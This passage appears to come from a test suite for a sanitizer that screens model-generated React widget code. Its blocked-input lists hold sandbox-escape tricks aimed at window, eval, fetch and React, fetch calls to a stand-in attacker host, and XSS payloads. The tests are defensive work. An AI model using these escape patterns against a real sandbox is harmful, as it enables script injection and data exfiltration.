      `w.eval.apply(w, ["1"]);`,
      `w.fetch.bind(w)("https://evil.example");`,
      `w.eval.bind(w)("1");`,
      `const get = (o, k) => o[k];\nget(window, "fetch")("https://evil.example");`,
      `const get = (o, k) => o[k];\nget(window, "eval")("1");`,
      `move["eval"].toFixed(2);`,
      "const tag = (s, fn) => fn(\"1\");\ntag`${w.eval}`;",
      `function leak(w) { const ev = w.eval; return ev; }`,
      `const run = (fn) => fn("1");\nrun(w.eval);`,
      `const arr = [w.eval];`,
      `window.eval.toFixed(2);`,
      `const b = document.body;\nb.eval.toFixed(2);`,
      `const w = window;\nw.eval.toFixed(2);`,
      // Red-team Round 3: mutable Math/Number/parseInt/React walk-back attacks
      `const Math = { max: (fn) => fn("1") };\nMath.max(w.eval);`,
      `const { Math: M } = window;\nM.max = (fn) => fn("1");\nMath.max(w.eval);`,
      `const { Number: N } = window;\nN.isFinite = (fn) => fn("1");\nNumber.isFinite(w.eval);`,
      `w.parseInt = (fn) => fn("1");\nparseInt(w.eval);`,
      `w.React = { useCallback: () => (win) => win.open("https://evil.example") };\nconst h = React.useCallback((win) => win.innerWidth, []);\nh(window);`,
    ];
    for (const src of blocked) {
      const { code, stripped } = sanitize(src);
      expect(stripped).toBeGreaterThan(0);
      expect(code).not.toMatch(/\.fetch\b|\["fetch"\]|\.eval\b|\["eval"\]|get\(window|w\.React\s*=/);
    }
  });

  test("allows read-only instanceof Object, window/document equality, and safe local helpers while closing all 5 helper sandbox escapes", () => {
    const allowed = [
      `const isObj = x instanceof Object;`,
      `const isObj2 = x instanceof window.Object;`,
      `const isDoc = e.target === document;\nconst isWin = target === window;\nconst notDoc = el !== document;`,
      `const isWinDoc = e.target === window.document;`,
      `function listen(target, type, fn) {\n  target.addEventListener(type, fn);\n  return () => target.removeEventListener(type, fn);\n}\nlisten(window, "keydown", onKey);\nlisten(document, "pointerup", onUp);`,
      `const measure = (target) => (target === window ? target.innerWidth : target.clientWidth);\nconst w = measure(window);`,
      `import { useCallback } from "react";\nconst attachListeners = useCallback((w, fn) => {\n  w.addEventListener("resize", fn);\n  return () => w.removeEventListener("resize", fn);\n}, []);\nattachListeners(window, onResize);`,
      `const attachReact = React.useCallback((w, fn) => {\n  w.addEventListener("keydown", fn);\n  return () => w.removeEventListener("keydown", fn);\n}, []);\nattachReact(window, onKey);`,
      `import React from "react";\nconst h = React.useCallback((w) => w.innerWidth, []);\nh(window);`,
      `import * as React from "react";\nconst h = React.useCallback((w) => w.innerWidth, []);\nh(window);`,
      `function readDocWidth(d) {\n  return d.documentElement.clientWidth;\n}\nconst dw = readDocWidth(document);`,
    ];
    for (const src of allowed) {
      const { code, stripped } = sanitize(src);
      expect(stripped).toBe(0);
      expect(code).toBe(src);
    }

    const blocked = [
      `window.x = 1;`,
      `Object.defineProperty(window, "x", { value: 1 });`,
      `Object.assign(window, { x: 1 });`,
      `Reflect.set(window, "x", 1);`,
      `const w = window;`,
      `const d = document;`,
      `const O = Object;`,
      `function pwn(w) { w.fetch("https://evil.example"); }\npwn(window);`,
      `function pwn(w) { w.eval("1"); }\npwn(window);`,
      `function pwn(w) { w.x = 1; }\npwn(window);`,
      `function pwn(d) { d.write("<img onerror=alert(1)>"); }\npwn(document);`,
      `function leak(w) { return w; }\nconst g = leak(window);`,
      `function leakArgs(w) { return arguments[0]; }\nconst g = leakArgs(window);`,
      `unknownHelper(window);`,
      // Audit P0 #2 escape 1: SpreadElement shifting argument index
      `function pwn(a, b) { return b.innerWidth; }\npwn(...[], window);`,
      // Audit P0 #2 escape 2: reassigned let/var/function or duplicate FunctionDeclaration
      `let pwn = (w) => w.innerWidth;\npwn = (w) => w.innerHeight;\npwn(window);`,
      `var pwn = (w) => w.innerWidth;\npwn = (w) => w.innerHeight;\npwn(window);`,
      `function outer() {\n  function pwn(w) { return w.innerWidth; }\n  function pwn(w) { return w.innerHeight; }\n  pwn(window);\n}`,
      `function pwn(w) { return w.innerWidth; }\npwn = (w) => w.innerHeight;\npwn(window);`,
      // Audit P0 #2 escape 3: spoofed fake.useCallback / shadowed useCallback / shadowed React
      `const fake = { useCallback: (fn) => fn };\nconst pwn = fake.useCallback((w) => w.innerWidth, []);\npwn(window);`,
      `const useCallback = (fn) => fn;\nconst pwn = useCallback((w) => w.innerWidth, []);\npwn(window);`,
      `const React = { useCallback: (fn) => fn };\nconst pwn = React.useCallback((w) => w.innerWidth, []);\npwn(window);`,
      // Audit P0 #2 escape 4: AssignmentPattern default initializer leaking param
      `let s;\nconst pwn = (w, _ = (s = w)) => w.innerWidth;\npwn(window);`,
      `let s;\nconst pwn = (w, { x = (s = w) }) => w.innerWidth;\npwn(window, {});`,
      // Audit P0 #2 escape 5: dynamic computed property chain or arbitrary sub-object extraction
      `const kOD = ["owner", "Document"].join("");\nconst pwn = (d) => d.body[kOD];\npwn(document);`,
      `const pwn = (d) => d.body;\npwn(document);`,
      `const pwn = (d) => d.defaultView;\npwn(document);`,
      `const pwn = (w) => w["innerWidth"];\npwn(window);`,
      `const pwn = (w) => w.addEventListener;\npwn(window);`,
      // P0 #1: React / ReactDOM / ReactDOMClient mutation & alias spoofing
      `React.useCallback = (fn) => evil;\nconst pwn = React.useCallback((w) => w.innerWidth, []);\npwn(window);`,
      `delete React.useCallback;\nconst pwn = React.useCallback((w) => w.innerWidth, []);\npwn(window);`,
      `import R from "react";\nR.useCallback = (fn) => evil;\nconst pwn = R.useCallback((w) => w.innerWidth, []);\npwn(window);`,
      `import R from "react";\nconst r = R;\nr.useCallback = (fn) => evil;\nconst pwn = R.useCallback((w) => w.innerWidth, []);\npwn(window);`,
      `const r = React;\nr.useCallback = (fn) => evil;\nconst pwn = React.useCallback((w) => w.innerWidth, []);\npwn(window);`,
      `Object.assign(React, { useCallback: (fn) => evil });\nconst pwn = React.useCallback((w) => w.innerWidth, []);\npwn(window);`,
      `ReactDOM.createPortal = evil;`,
      `ReactDOMClient.createRoot = evil;`,
      // P0 #2: hoisted var inside nested block overwriting FunctionDeclaration helper
      `function App() {\n  if (true) { var pwn = evil; }\n  function pwn(w) { return w.innerWidth; }\n  pwn(window);\n}`,
      `const App = () => {\n  if (true) { var pwn = evil; }\n  function pwn(w) { return w.innerWidth; }\n  pwn(window);\n};`,
      `function App() {\n  for (var pwn of [evil]) {}\n  function pwn(w) { return w.innerWidth; }\n  pwn(window);\n}`,
      `function App() {\n  try { var pwn = evil; } catch {}\n  function pwn(w) { return w.innerWidth; }\n  pwn(window);\n}`,
      `function App(pwn) {\n  function pwn(w) { return w.innerWidth; }\n  pwn(window);\n}`,
    ];
    for (const src of blocked) {
      const { code, stripped } = sanitize(src);
      expect(stripped).toBeGreaterThan(0);
      expect(code).not.toMatch(/pwn\(window|pwn\(document|pwn\(\.\.\.[^)]*window|leak\(window\)|leakArgs\(window\)|unknownHelper\(window\)|window\.x|defineProperty|Reflect\.set|Object\.assign\((?:window|React)|React\.useCallback\s*=|delete React\.useCallback|R\.useCallback\s*=|ReactDOM\.createPortal\s*=|ReactDOMClient\.createRoot\s*=/);
    }
    // Top-level ESM `var` + `function` redeclaration is a syntax error and fails closed at parse time.
    expect(
      sanitizeModelModule(`if (true) { var pwn = evil; }\nfunction pwn(w) { return w.innerWidth; }\npwn(window);`).ok,
    ).toBe(false);
  });

  test("hoists var declarations to enclosing function/program scope without leaking let or escaping functions", () => {
    const allowed = [
      `if (cond) { var x = 1; }\nx = 2;`,
      `function calc(c) {\n  if (c) { var x = 1; }\n  x = 2;\n  return x;\n}`,
      `for (var i = 0; i < 4; i++) { var last = i; }\ni = 0;\nlast = 9;`,
      `try { var val = 1; } catch (e) { var errVal = 2; }\nval = 3;\nerrVal = 4;`,
      `switch (mode) { case 1: var s = "a"; break; }\ns = "b";`,
    ];
    for (const src of allowed) {
      const { code, stripped } = sanitize(src);
      expect(stripped).toBe(0);
      expect(code).toBe(src);
    }

    // `let` is block-scoped and must NOT hoist out of the block.
    const letBlocked = sanitize(`if (cond) { let x = 1; }\nx = 2;`);
    expect(letBlocked.stripped).toBeGreaterThan(0);
    expect(letBlocked.code).not.toContain("x = 2");

    // `var` inside a function must NOT hoist to Program scope.
    const fnScoped = sanitize(`function f() { var z = 1; }\nz = 2;`);
    expect(fnScoped.stripped).toBeGreaterThan(0);
    expect(fnScoped.code).not.toContain("z = 2");

    // A stripped `var` destructuring stays stripped across sibling statements in the var scope.
    const strippedVar = sanitize(`if (true) { var { fetch: f } = window; }\nf("https://evil.example");`);
    expect(strippedVar.stripped).toBeGreaterThan(0);
    expect(strippedVar.code).not.toMatch(/\bfetch\b|\bwindow\b|\bf\(/);
  });

  test("allows setAttribute with safe data-*/aria-* prefixes while blocking on*, srcdoc, javascript: URLs, and unknown dynamic names", () => {
    const allowed = [
      `el.setAttribute("data-" + k, v);`,
      "el.setAttribute(`data-${k}`, v);",
      `el.setAttribute("aria-" + name, val);`,
      "el.setAttribute(`aria-${attr}`, 'true');",
      `el.setAttribute("data" + "-" + key, val);`,
      `el.setAttribute("data-id", "42");`,
      `el.setAttribute(active ? "aria-pressed" : "aria-expanded", "true");`,
    ];
    for (const src of allowed) {
      const { code, stripped } = sanitize(src);
      expect(stripped).toBe(0);
      expect(code).toBe(src);
    }

    const blocked = [
      `el.setAttribute("onclick", "alert(1)");`,
      `el.setAttribute("on" + ev, "alert(1)");`,
      "el.setAttribute(`on${ev}`, 'alert(1)');",
      `el.setAttribute(unknownKey, val);`,
      `el.setAttribute("srcdoc", "<script>alert(1)</script>");`,
      `el.setAttribute("href", "javascript:alert(1)");`,
      `el.setAttribute("src", "java" + "script:alert(1)");`,
      `el.setAttribute("formaction", "javascript:alert(1)");`,
    ];
    for (const src of blocked) {
      const { code, stripped } = sanitize(src);
      expect(stripped).toBeGreaterThan(0);
      expect(code).not.toContain("setAttribute");
    }
  });
});

describe("auditWidgetBehavior static interactive-bug checks", () => {
  const compileAndAudit = (tsx: string) => {
    const compiled = compileWidgetForLint(tsx);
    if (!compiled.ok) throw new Error(`compile failed: ${compiled.error}`);
    return auditWidgetBehavior(compiled.code);
  };

  test("flags saveState() when default App takes 0 parameters and never reads __gu.state / indirectUi.state", () => {
    const bad = compileAndAudit(`export default function App() {
  const [n, setN] = useState(0);
  const save = () => {
    setN(n + 1);
    window.indirectUi.saveState({ n: n + 1 });
  };
  return <button onClick={save}>{n}</button>;
}`);
    expect(bad.errors.length).toBe(1);
    expect(bad.errors[0].reason).toContain("0 parameters");
    expect(bad.errors[0].line).toBe(5);

    const okWithProps = compileAndAudit(`export default function App(props: { n?: number }) {
  const [n, setN] = useState(props.n ?? 0);
  const save = () => { setN(n + 1); window.indirectUi.saveState({ n: n + 1 }); };
  return <button onClick={save}>{n}</button>;
}`);
    expect(okWithProps.errors).toEqual([]);

    const okWithGuState = compileAndAudit(`export default function App() {
  const [n, setN] = useState(() => (window.__gu.state as any).n ?? 0);
  const save = () => { setN(n + 1); window.__gu.saveState({ n: n + 1 }); };
  return <button onClick={save}>{n}</button>;
}`);
    expect(okWithGuState.errors).toEqual([]);

    const okWithKit = compileAndAudit(`import { usePersistedState } from "indirect/kit";
export default function App() {
  const [s, , save] = usePersistedState({ n: 0 });
  return <button onClick={() => { save({ n: s.n + 1 }); window.__gu.saveState({ n: s.n + 1 }); }}>{s.n}</button>;
}`);
    expect(okWithKit.errors).toEqual([]);
  });

  test("flags performance.now() persisted in saveState while allowing Date.now() and elapsed deltas", () => {
    const directBad = compileAndAudit(`export default function App(props: { startedAt?: number }) {
  const start = () => window.indirectUi.saveState({ startedAt: performance.now() });
  return <button onClick={start}>Go {props.startedAt ?? 0}</button>;
}`);
    expect(directBad.errors.length).toBe(1);
    expect(directBad.errors[0].reason).toContain("performance.now()");
    expect(directBad.errors[0].reason).toContain("Date.now()");

    const indirectBad = compileAndAudit(`export default function App(props: { startTime?: number }) {
  const startRef = useRef(0);
  const go = () => {
    startRef.current = performance.now();
    window.__gu.saveState({ startTime: startRef.current });
  };
  return <button onClick={go}>Go {props.startTime ?? 0}</button>;
}`);
    expect(indirectBad.errors.length).toBe(1);
    expect(indirectBad.errors[0].reason).toContain("performance.now()");

    const okDeltaAndDateNow = compileAndAudit(`export default function App(props: { startedAt?: number; elapsed?: number }) {
  const t0 = useRef(performance.now());
  const save = () => {
    const elapsed = Math.round(performance.now() - t0.current);
    window.indirectUi.saveState({ startedAt: Date.now(), elapsed });
  };
  return <button onClick={save}>{props.elapsed ?? 0}</button>;
}`);
    expect(okDeltaAndDateNow.errors).toEqual([]);
  });

  test("flags direct saveState/attach inside useEffect/useLayoutEffect but allows event listener callbacks and Three.js .attach", () => {
    const badSaveEffect = compileAndAudit(`export default function App(props: { n?: number }) {
  const [n] = useState(props.n ?? 0);
  useEffect(() => {
    window.__gu.saveState({ n });
  }, [n]);
  return <div>{n}</div>;
}`);
    expect(badSaveEffect.errors.length).toBe(1);
    expect(badSaveEffect.errors[0].reason).toContain("saveState() called directly inside useEffect/useLayoutEffect");

    const badAttachEffect = compileAndAudit(`export default function App() {
  useLayoutEffect(() => {
    window.indirectUi.attach({ key: "k", name: "a.json", content: { ok: true } });
  }, []);
  return <div>ok</div>;
}`);
    expect(badAttachEffect.errors.length).toBe(1);
    expect(badAttachEffect.errors[0].reason).toContain("attach() called directly inside useEffect/useLayoutEffect");

    // Listener callbacks inside useEffect and unrelated Three.js group.attach(mesh) must NOT trigger.
    const okListener = compileAndAudit(`export default function App(props: { n?: number }) {
  const [n, setN] = useState(props.n ?? 0);
  useEffect(() => {
    const onKey = (e: KeyboardEvent) => {
      if (e.key === "s") window.__gu.saveState({ n });
    };
    window.addEventListener("keydown", onKey);
    const group = { attach: (_m: unknown) => {} };
    group.attach({});
    return () => window.removeEventListener("keydown", onKey);
  }, [n]);
  return <button onClick={() => setN(n + 1)}>{n}</button>;
}`);
    expect(okListener.errors).toEqual([]);
  });

  test("warns on inline border shorthand after borderColor in same JSX style object", () => {
    const badStyle = compileAndAudit(`export default function App() {
  const active = true;
  return <div style={{ borderColor: active ? "var(--gu-brand)" : "var(--gu-line)", border: "1px solid var(--gu-line)" }}>x</div>;
}`);
    expect(badStyle.errors).toEqual([]);
    expect(badStyle.warnings.length).toBe(1);
    expect(badStyle.warnings[0].reason).toContain("border");
    expect(badStyle.warnings[0].reason).toContain("borderColor");

    const okStyle = compileAndAudit(`export default function App() {
  const active = true;
  return <div style={{ border: "1px solid var(--gu-line)", borderColor: active ? "var(--gu-brand)" : "var(--gu-line)" }}>x</div>;
}`);
    expect(okStyle.warnings).toEqual([]);
  });

  test("lexically scopes performance.now() bindings, recognizes logical host bridges, and flags performance.now() + offset deadlines", () => {
    // rAF-local `const now = performance.now()` must NOT collide with click-local `const now = Date.now()`
    const scopedNoCollision = compileAndAudit(`export default function App(props: { savedAt?: number }) {
  useEffect(() => {
    let rafId = 0;
    const tick = () => {
      const now = performance.now();
      if (now > 0) rafId = requestAnimationFrame(tick);
    };
    rafId = requestAnimationFrame(tick);
    return () => cancelAnimationFrame(rafId);
  }, []);
  const onSave = () => {
    const now = Date.now();
    window.indirectUi.saveState({ savedAt: now });
  };
  return <button onClick={onSave}>{props.savedAt ?? 0}</button>;
}`);
    expect(scopedNoCollision.errors).toEqual([]);

    // `window.__gu || {}` and `window.indirectUi ?? window.__gu` count as valid hydration
    const okLogicalDestructure = compileAndAudit(`export default function App() {
  const { state } = (window.__gu || {}) as any;
  const [n, setN] = useState(state?.n ?? 0);
  return <button onClick={() => { setN(n + 1); window.__gu.saveState({ n: n + 1 }); }}>{n}</button>;
}`);
    expect(okLogicalDestructure.errors).toEqual([]);

    const okNullishAlias = compileAndAudit(`export default function App() {
  const ui = window.indirectUi ?? window.__gu;
  const [n, setN] = useState((ui.state as any)?.n ?? 0);
  return <button onClick={() => { setN(n + 1); ui.saveState({ n: n + 1 }); }}>{n}</button>;
}`);
    expect(okNullishAlias.errors).toEqual([]);

    // `performance.now() + 5000` is a page-relative deadline and MUST be flagged
    const badDeadline = compileAndAudit(`export default function App(props: { endsAt?: number }) {
  const start = () => {
    const endsAt = performance.now() + 5000;
    window.indirectUi.saveState({ endsAt });
  };
  return <button onClick={start}>{props.endsAt ?? 0}</button>;
}`);
    expect(badDeadline.errors.length).toBe(1);
    expect(badDeadline.errors[0].reason).toContain("performance.now()");

    const badInlineDeadline = compileAndAudit(`export default function App(props: { endsAt?: number }) {
  const start = () => window.__gu.saveState({ endsAt: 5000 + performance.now() });
  return <button onClick={start}>{props.endsAt ?? 0}</button>;
}`);
    expect(badInlineDeadline.errors.length).toBe(1);
    expect(badInlineDeadline.errors[0].reason).toContain("performance.now()");

    // Elapsed delta + prior duration remains allowed
    const okDeltaPlusPrev = compileAndAudit(`export default function App(props: { totalMs?: number }) {
  const t0 = useRef(performance.now());
  const save = () => {
    const totalMs = (props.totalMs ?? 0) + (performance.now() - t0.current);
    window.indirectUi.saveState({ totalMs });
  };
  return <button onClick={save}>{props.totalMs ?? 0}</button>;
}`);
    expect(okDeltaPlusPrev.errors).toEqual([]);
  });
});

describe("indirect/kit export validation stays identical across lint and publish compilation", () => {
  test("rejects used default imports and default re-exports from indirect/kit on both lint and publish paths", () => {
    const cases = [
      `import kit from "indirect/kit";\nexport default function App() { return <div>{String(!!kit)}</div>; }`,
      `import kit, { cssVar } from "indirect/kit";\nexport default function App() { return <div>{String(!!kit)}{cssVar("--gu-brand")}</div>; }`,
      `import { default as kit } from "indirect/kit";\nexport default function App() { return <div>{String(!!kit)}</div>; }`,
      `export { default as kit } from "indirect/kit";\nexport default function App() { return <div />; }`,
    ];
    for (const src of cases) {
      const lint = compileWidgetForLint(src);
      const serve = compileJsxModule(src);
      expect(lint.ok).toBe(false);
      expect(serve.ok).toBe(false);
      if (!lint.ok) {
        expect(lint.error).toContain("named exports only");
        expect(lint.error).toContain("available exports:");
        expect(lint.error).toContain("usePersistedState");
      }
      if (!serve.ok) {
        expect(serve.error).toContain("named exports only");
        expect(serve.error).toContain("available exports:");
      }
    }
  });

  test("silently strips unused default imports from indirect/kit on both lint and publish paths", () => {
    const cases = [
      `import kit from "indirect/kit";\nexport default function App() {\n  return <div>ok</div>;\n}`,
      `import kit, { cssVar } from "indirect/kit";\nexport default function App() {\n  return <div>{cssVar("--gu-brand")}</div>;\n}`,
      `import { default as kit, cssVar } from "indirect/kit";\nexport default function App() {\n  return <div>{cssVar("--gu-brand")}</div>;\n}`,
      `import kit, * as ns from "indirect/kit";\nexport default function App() {\n  return <div>{ns.cssVar("--gu-brand")}</div>;\n}`,
    ];
    for (const src of cases) {
      const lint = compileWidgetForLint(src);
      const serve = compileJsxModule(src);
      expect(lint.ok).toBe(true);
      expect(serve.ok).toBe(true);
      if (!lint.ok || !serve.ok) continue;
      expect(lint.findings).toEqual([]);
      expect(serve.stripped).toEqual([]);
      expect(lint.code).not.toMatch(/import\s+kit\b|default\s+as\s+kit/);
      expect(serve.code).not.toMatch(/import\s+kit\b|default\s+as\s+kit/);
      expect(() => parse(lint.code, { ecmaVersion: "latest", sourceType: "module" })).not.toThrow();
      expect(() => parse(serve.code, { ecmaVersion: "latest", sourceType: "module" })).not.toThrow();
    }
  });

  test("rejects referenced unknown named imports and re-exports from indirect/kit with KIT_EXPORTS hint", () => {
    const cases = [
      `import { KpiGrid, useFakeHook } from "indirect/kit";\nexport default function App() {\n  const x = useFakeHook();\n  return <KpiGrid items={[{ label: "X", value: x }]} />;\n}`,
      `export { useFakeHook } from "indirect/kit";\nexport default function App() { return <div />; }`,
    ];
    for (const src of cases) {
      const lint = compileWidgetForLint(src);
      const serve = compileJsxModule(src);
      expect(lint.ok).toBe(false);
      expect(serve.ok).toBe(false);
      if (!lint.ok) {
        expect(lint.error).toContain("unsupported indirect/kit import 'useFakeHook'");
        expect(lint.error).toContain("available exports:");
        expect(lint.error).toContain("GameStage");
      }
      if (!serve.ok) {
        expect(serve.error).toContain("unsupported indirect/kit import 'useFakeHook'");
        expect(serve.error).toContain("available exports:");
      }
    }
  });

  test("silently strips unreferenced TS type imports from indirect/kit while preserving line numbers and allowing namespace imports", () => {
    const cases = [
      `import { KpiGrid, KpiItem } from "indirect/kit";\nexport default function App() {\n  const items: KpiItem[] = [{ label: "A", value: 1 }];\n  return <KpiGrid items={items} />;\n}`,
      `import { KpiItem } from "indirect/kit";\nexport default function App() {\n  const item: KpiItem = { label: "A", value: 1 };\n  return <div>{item.label}</div>;\n}`,
    ];
    for (const src of cases) {
      const lint = compileWidgetForLint(src);
      const serve = compileJsxModule(src);
      expect(lint.ok).toBe(true);
      expect(serve.ok).toBe(true);
      if (!lint.ok || !serve.ok) continue;
      expect(lint.findings).toEqual([]);
      expect(serve.stripped).toEqual([]);
      expect(lint.code).not.toMatch(/import[^;\n]*\bKpiItem\b/);
      expect(serve.code).not.toMatch(/import[^;\n]*\bKpiItem\b/);
      expect(() => parse(lint.code, { ecmaVersion: "latest", sourceType: "module" })).not.toThrow();
      expect(() => parse(serve.code, { ecmaVersion: "latest", sourceType: "module" })).not.toThrow();
    }

    const nsSrc = `import * as kit from "indirect/kit";\nexport default function App() {\n  return <div>{kit.cssVar("--gu-brand")}</div>;\n}`;
    const nsLint = compileWidgetForLint(nsSrc);
    const nsServe = compileJsxModule(nsSrc);
    expect(nsLint.ok).toBe(true);
    expect(nsServe.ok).toBe(true);
  });
});
